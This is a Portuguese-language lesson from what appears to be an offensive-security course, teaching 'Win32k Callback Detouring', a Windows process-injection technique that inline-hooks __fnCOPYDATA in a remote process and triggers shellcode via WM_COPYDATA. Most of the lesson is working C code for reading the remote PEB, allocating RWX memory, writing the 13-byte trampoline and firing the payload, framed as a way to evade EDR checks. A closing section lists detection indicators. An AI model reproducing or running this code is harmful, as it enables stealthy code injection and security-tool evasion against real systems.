# 📘 5.11 — Win32k Callback Detouring: Gancho Embutido na KCT — Nível Iniciante

> **Objetivo:** Entender o que é o Win32k Callback Detouring, por que ele é uma variação da injeção de KCT que **não modifica o ponteiro do PEB**, como funciona o gancho inline de 13 bytes na função `__fnCOPYDATA`, e como acionar o shellcode via `WM_COPYDATA`. Escrito para quem nunca ouviu falar de KCT, de gancho inline ou de `WM_COPYDATA`.

---

## 🧩 1. O Conceito (com suas palavras)

Na lição 5.10, você viu a **injeção básica de KCT**: você copia a `KernelCallbackTable` para uma nova alocação, substitui uma entrada (ex: `__fnCOPYDATA`) por um ponteiro para o shellcode, e escreve o novo endereço da KCT em `PEB.KernelCallbackTable`. Quando uma mensagem `WM_COPYDATA` chega, o kernel chama o **seu shellcode**.

**O problema da injeção básica:** o campo `PEB.KernelCallbackTable` agora aponta para uma **alocação privada** (MEM_PRIVATE), em vez da tabela original da `user32.dll`. Qualquer EDR ou analisador que verifique esse ponteiro **encontra uma anomalia óbvia**.

**A variação do Win32k Callback Detouring:** em vez de modificar o **ponteiro** no PEB, você modifica os **primeiros bytes da função `__fnCOPYDATA`** (o corpo da função) para que ela salte para o seu shellcode. O `PEB.KernelCallbackTable` **continua apontando para a tabela original** — nada no ponteiro mudou. A modificação está no **corpo da função**, que é **restaurado** após a execução do shellcode.

**Por que isso importa?**
Porque **evita a anomalia do ponteiro PEB**. O `PEB.KernelCallbackTable` ainda aponta para a tabela KCT original. A modificação está no corpo da função, que é restaurado após a execução do shellcode. É **menos persistente**, mas **evita a anomalia do ponteiro PEB**.

**Analogia:** A injeção básica é como **trocar o número na lista telefônica** (o ponteiro do PEB). O Win32k Callback Detouring é como **trocar o que a pessoa atende** (o corpo da função), mas o número na lista continua o mesmo.

---

## 🧠 2. A Lógica: Como o Win32k Callback Detouring Funciona (Passo a Passo)

### 2.1 A Diferença: Entrada em Tabela vs. Corpo de Função

| Injeção Básica de KCT | Desvio de Retorno de Chamada Win32k |
| :--- | :--- |
| O que é modificado: `PEB.KernelCallbackTable` (ponteiro) | O que é modificado: bytes de `__fnCOPYDATA` (corpo da função). |
| Ponteiro KCT em PEB: alterado para nova alocação | Ponteiro KCT em PEB: **inalterado**. |
| Corpo da função: inalterado | Corpo da função: os primeiros 13 bytes foram sobrescritos. |
| Restauração: não restaurado (novo KCT permanece) | Restauração: bytes restaurados após a execução. |
| Sinal de detecção: `PEB.KCT` → alocação MEM_PRIVATE | Sinal de detecção: `VirtualProtect` no código `user32.dll`. |
| Longevidade: persistente (até a restauração do KCT) | Longevidade: transitório (gancho removido depois). |

**Na injeção básica de KCT**, qualquer pessoa que verifique `PEB.KernelCallbackTable` encontrará um **ponteiro para uma alocação privada** em vez da tabela original da `user32.dll` — uma **anomalia óbvia**.

**No desvio de retorno de chamada**, `PEB.KernelCallbackTable` **ainda aponta para a tabela KCT original**. A modificação está no **corpo da função**, que é restaurado após a execução do shellcode. **Menos persistente, mas evita a anomalia do ponteiro PEB.**

### 2.2 A KCT e o `__fnCOPYDATA`

`PEB.KernelCallbackTable` aponta para uma **tabela de ponteiros de funções de retorno de chamada** do modo usuário. Quando o `win32k.sys` (o subsistema Win32 do modo kernel) precisa chamar o modo usuário para operações de GUI, ele usa essa tabela.

Cada entrada é um **ponteiro de função** para um manipulador em `user32.dll`. `__fnCOPYDATA` é o manipulador para **mensagens `WM_COPYDATA`** — mensagens que passam dados entre processos.

O **índice na KCT** determina qual função lida com qual tipo de mensagem. A tabela completa é definida como `defs.h` — uma estrutura `KERNELCALLBACKTABLE` de ponteiros de função que corresponde ao layout esperado do kernel.

### 2.3 Os 6 Passos

**Passo 1 — Leia o PEB remoto e o KCT:**
```c
PROCESS_BASIC_INFORMATION pbi = {};
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), NULL);

PEB peb = {};
NtReadVirtualMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), NULL);

KERNELCALLBACKTABLE kct = {};
NtReadVirtualMemory(hProcess, peb.KernelCallbackTable, &kct, sizeof(kct), NULL);
// kct.__fnCOPYDATA agora contém o endereço remoto da função __fnCOPYDATA
```
Isso fornece o **endereço exato da função `__fnCOPYDATA`** no espaço de endereçamento do processo alvo.

**Passo 2 — Alocar RWX e escrever o shellcode:**
```c
PVOID remoteShellcodeAddr = NULL;
SIZE_T shellcodeSize = sizeof(g_CalcSh);
NtAllocateVirtualMemory(hProcess, &remoteShellcodeAddr, 0, &shellcodeSize,
    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

NtWriteVirtualMemory(hProcess, remoteShellcodeAddr, g_CalcSh, sizeof(g_CalcSh), NULL);
```
Alocação padrão de shellcode. O shellcode reside em `remoteShellcodeAddr` no processo alvo.

**Passo 3 — Inicializar o Hook (salvar bytes + `VirtualProtect`):**
```c
int InitializeHookRemote(HANDLE hProcess, PVOID pRemoteFunc, PVOID pRemoteDetour,
                         PINLINEHOOKTABLE Hook) {
    Hook->pOriginalFunction = pRemoteFunc;    // endereço de __fnCOPYDATA
    Hook->pFunctionDetour = pRemoteDetour;    // remoteShellcodeAddr

    // Salva os 13 bytes originais para restauração
    NtReadVirtualMemory(hProcess, pRemoteFunc, Hook->pObjBytes, JMP_SIZE, NULL);

    // Torna __fnCOPYDATA gravável
    PVOID base = pRemoteFunc;
    SIZE_T size = JMP_SIZE;
    NtProtectVirtualMemory(hProcess, &base, &size,
        PAGE_EXECUTE_READWRITE, &Hook->dwOldProtection);
}
```
O `pObjBytes` array salva o **prólogo da função original**. `dwOldProtection` salva as permissões originais da página para restauração.

**Passo 4 — Instale o Trampolim de 13 Bytes (o passo fundamental):**
```c
int InstallHookRemote(HANDLE hProcess, PINLINEHOOKTABLE Hook) {
    BYTE g_Jump[] = {
        0x49, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov r10, pRemoteDetour
        0x41, 0xFF, 0xE2                                              // jmp r10
    };

    UINT64 uPatch = (UINT64)(Hook->pFunctionDetour);
    RtlCopyMemory(&g_Jump[2], &uPatch, sizeof(uPatch));  // insere o endereço de 8 bytes

    NtWriteVirtualMemory(hProcess, Hook->pOriginalFunction, g_Jump, sizeof(g_Jump), NULL);
}
```

**Desmontagem do trampolim:**

| Bytes | Instrução | Significado |
| :--- | :--- | :--- |
| `49 BA xx xx xx xx xx xx xx xx` | `mov r10, imm64` | Carrega o endereço do shellcode em `r10`. |
| `41 FF E2` | `jmp r10` | Vai para o shellcode. |

**Total: 13 bytes (`JMP_SIZE`).** O `r10` registrador é usado porque **não faz parte dos registradores de argumento** da convenção de chamada x64 padrão (`rcx`, `rdx`, `r8`, `r9`), evitando qualquer corrupção dos argumentos passados para `__fnCOPYDATA`.

**Depois de `InstallHookRemote`:**
- Os primeiros 13 bytes do `__fnCOPYDATA` alvo são substituídos pelo trampolim.
- O restante da função permanece inalterado.
- `PEB.KernelCallbackTable` **ainda aponta para o KCT original** — nada na tabela mudou.
- Apenas o **corpo da função** é modificado.

**Passo 5 — Acionar via `WM_COPYDATA`:**
```c
HWND hWnd = getHWNDbyPID(pid);
// getHWNDbyPID: CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD) -> itera threads do PID alvo
// EnumThreadWindows -> encontra uma janela visível

WCHAR msg[] = L"bruh-bruh-bruh";
COPYDATASTRUCT cds = { 1, (DWORD)wcslen(msg) * 2, msg };

SendMessageW(hWnd, WM_COPYDATA, (WPARAM)hWnd, (LPARAM)&cds);
```

`SendMessageW` é **síncrono** — ele **bloqueia** até que a thread de destino processe a mensagem e o retorno de chamada seja concluído. A sequência:

```
SendMessageW(WM_COPYDATA)
  → win32k.sys processa a mensagem
  → kernel chama o modo usuário via PEB.KernelCallbackTable[__fnCOPYDATA_index]
  → atinge o trampolim: mov r10, shellcodeAddr; jmp r10
  → shellcode executa (calc.exe abre)
  → shellcode retorna
  → __fnCOPYDATA "retorna" para win32k
  → SendMessageW retorna ao chamador
```

**Passo 6 — Remova o gancho:**
```c
int RemoveHookRemote(HANDLE hProcess, PINLINEHOOKTABLE Hook) {
    ULONG tmpProtection = 0;
    PVOID funcBaseAddr = Hook->pOriginalFunction;
    SIZE_T regionSize = JMP_SIZE;

    NtWriteVirtualMemory(hProcess, Hook->pOriginalFunction, Hook->pObjBytes, JMP_SIZE, NULL);
    NtProtectVirtualMemory(hProcess, &funcBaseAddr, &regionSize,
        Hook->dwOldProtection, &tmpProtection);
}
```
**Restaura os 13 bytes originais** e a **proteção de página original**. Depois disso, `__fnCOPYDATA` retorna ao seu estado original, **sem modificações**. A janela de gancho estava aberta apenas durante a `SendMessageW` chamada.

### 2.4 A Estrutura `INLINEHOOKTABLE`

```c
#define JMP_SIZE 13

typedef struct _INLINEHOOKTABLE {
    PVOID pOriginalFunction;    // endereço de __fnCOPYDATA no alvo
    PVOID pFunctionDetour;      // endereço do shellcode no alvo
    BYTE  pObjBytes[JMP_SIZE];  // 13 bytes originais salvos
    DWORD dwOldProtection;      // proteção de página original
} INLINEHOOKTABLE, *PINLINEHOOKTABLE;
```

### 2.5 Por Que `__fnCOPYDATA` e Não Outros Retornos de Chamada?

`WM_COPYDATA` é uma mensagem padrão entre processos que `SendMessageW` pode ser entregue externamente. O `__fnCOPYDATA` retorno de chamada é acionado **sincronamente** quando essa mensagem chega. Outras entradas KCT exigem operações de desenho ou outros eventos de GUI que são **mais difíceis de acionar** de forma confiável a partir de um processo externo.

**Qualquer função de retorno que possa ser acionada externamente de forma confiável é uma candidata.** `WM_COPYDATA` é conveniente porque:
- Pode ser enviado a partir de um processo completamente separado.
- Dispara **sincronamente** via `SendMessageW`.
- A `COPYDATASTRUCT` payload pode transportar dados arbitrários.
- A maioria dos processos com interface gráfica possui uma janela que pode recebê-los.

---

## 💻 3. O Código: Win32k Callback Detouring (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
#include <windows.h>
#include <stdio.h>

// 1. Estrutura do hook inline
#define JMP_SIZE 13
typedef struct _INLINEHOOKTABLE {
    PVOID pOriginalFunction;
    PVOID pFunctionDetour;
    BYTE  pObjBytes[JMP_SIZE];
    DWORD dwOldProtection;
} INLINEHOOKTABLE, *PINLINEHOOKTABLE;

// 2. Inicializa o hook (salva os bytes originais e torna a página gravável)
int InitializeHookRemote(HANDLE hProcess, PVOID pRemoteFunc, PVOID pRemoteDetour,
                         PINLINEHOOKTABLE Hook) {
    Hook->pOriginalFunction = pRemoteFunc;
    Hook->pFunctionDetour = pRemoteDetour;

    NtReadVirtualMemory(hProcess, pRemoteFunc, Hook->pObjBytes, JMP_SIZE, NULL);

    PVOID base = pRemoteFunc;
    SIZE_T size = JMP_SIZE;
    NtProtectVirtualMemory(hProcess, &base, &size, PAGE_EXECUTE_READWRITE, &Hook->dwOldProtection);
    return 0;
}

// 3. Instala o trampolim de 13 bytes
int InstallHookRemote(HANDLE hProcess, PINLINEHOOKTABLE Hook) {
    BYTE g_Jump[] = {
        0x49, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x41, 0xFF, 0xE2
    };

    UINT64 uPatch = (UINT64)(Hook->pFunctionDetour);
    RtlCopyMemory(&g_Jump[2], &uPatch, sizeof(uPatch));

    NtWriteVirtualMemory(hProcess, Hook->pOriginalFunction, g_Jump, sizeof(g_Jump), NULL);
    return 0;
}

// 4. Remove o hook (restaura os bytes originais e a proteção)
int RemoveHookRemote(HANDLE hProcess, PINLINEHOOKTABLE Hook) {
    ULONG tmpProtection = 0;
    PVOID funcBaseAddr = Hook->pOriginalFunction;
    SIZE_T regionSize = JMP_SIZE;

    NtWriteVirtualMemory(hProcess, Hook->pOriginalFunction, Hook->pObjBytes, JMP_SIZE, NULL);
    NtProtectVirtualMemory(hProcess, &funcBaseAddr, &regionSize,
        Hook->dwOldProtection, &tmpProtection);
    return 0;
}

int main() {
    // (Código para encontrar o PID, o HWND, abrir o processo, ler o PEB e o KCT)
    // ...

    // 5. Aloca o shellcode no alvo
    PVOID remoteShellcodeAddr = NULL;
    SIZE_T shellcodeSize = sizeof(g_CalcSh);
    NtAllocateVirtualMemory(hProcess, &remoteShellcodeAddr, 0, &shellcodeSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    NtWriteVirtualMemory(hProcess, remoteShellcodeAddr, g_CalcSh, sizeof(g_CalcSh), NULL);

    // 6. Inicializa o hook na função __fnCOPYDATA
    INLINEHOOKTABLE hook = {};
    InitializeHookRemote(hProcess, (PVOID)kct.__fnCOPYDATA, remoteShellcodeAddr, &hook);

    // 7. Instala o trampolim
    InstallHookRemote(hProcess, &hook);

    // 8. Aciona via WM_COPYDATA
    WCHAR msg[] = L"bruh-bruh-bruh";
    COPYDATASTRUCT cds = { 1, (DWORD)wcslen(msg) * 2, msg };
    SendMessageW(hWnd, WM_COPYDATA, (WPARAM)hWnd, (LPARAM)&cds);

    // 9. Remove o hook (restaura os bytes originais)
    RemoveHookRemote(hProcess, &hook);

    return 0;
}
```

**O que cada linha faz:**
- `InitializeHookRemote(...)` → salva os 13 bytes originais da `__fnCOPYDATA` e torna a página gravável.
- `InstallHookRemote(...)` → instala o trampolim de 13 bytes (`mov r10, shellcodeAddr; jmp r10`).
- `SendMessageW(hWnd, WM_COPYDATA, ...)` → envia a mensagem que aciona o callback (agora com o trampolim).
- `RemoveHookRemote(...)` → restaura os 13 bytes originais e a proteção da página.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, linkando `user32.lib`, `ntdll.lib`).
2. **Abra o Notepad** (ou qualquer processo GUI).
3. **Rode** o programa. O shellcode deve executar (ex: a calculadora deve abrir).
4. **Verifique** se **não** houve `CreateRemoteThread` (o que é o ponto da técnica).
5. **Conclusão:** Se o shellcode executou **sem** `CreateRemoteThread` e o ponteiro `PEB.KernelCallbackTable` **não foi alterado**, você **entendeu** o Win32k Callback Detouring.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O processo alvo não tem `KernelCallbackTable`:** o processo alvo pode não ter `user32.dll` carregada. Use um processo GUI.
- **O shellcode não executa:** verifique se o `SendMessageW` foi chamado com uma mensagem que aciona o callback correto (`WM_COPYDATA` para `__fnCOPYDATA`).
- **O processo alvo crasha:** você modificou a `__fnCOPYDATA` sem restaurar os bytes originais. Sempre use `RemoveHookRemote`.
- **O EDR vê:** tornar uma página `__fnCOPYDATA` gravável requer permissão de escrita `NtProtectVirtualMemory` em uma **seção de código** dentro da `user32.dll` — uma página de código baseada em imagem, normalmente somente leitura. Alterar sua proteção é **detectado pelo ETW-TI** e é um **IOC de alta relevância** — essencialmente, nenhum software legítimo modifica as seções de código das DLLs do sistema em tempo de execução. O **PE-Sieve**, o **Moneta** e qualquer analisador de memória que compare bytes de DLL na memória com valores em disco detectarão o **trampolim** mesmo que o gancho esteja presente por apenas milissegundos. O **shellcode ainda reside em uma região RWX privada anônima** — o mesmo IOC da injeção de shellcode padrão. O envio de mensagens `WM_COPYDATA` de um processo não relacionado para outro `notepad.exe` é **anormal**. O `NtWriteVirtualMemory` atacando uma **página de código** em um processo remoto (em oposição a uma seção de dados) é **incomum**. Combinado com o `NtProtectVirtualMemory` na mesma página, a sequência forma uma **assinatura reconhecível**.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Outras entradas da KCT:** estude o uso de `__fnDWORD`, `__fnNCDESTROY`, `__fnCOPYGLOBALDATA` como gatilhos alternativos.
- **Inline Hooking:** estude como o inline hooking funciona em geral (o trampolim, o salvamento dos bytes originais, a restauração).
- **PEB integrity monitoring:** estude como os EDRs detectam a escrita em `PEB+0x058`.
- **ETW-TI:** estude como o ETW do kernel registra `NtProtectVirtualMemory` e `NtWriteVirtualMemory` em páginas de código.

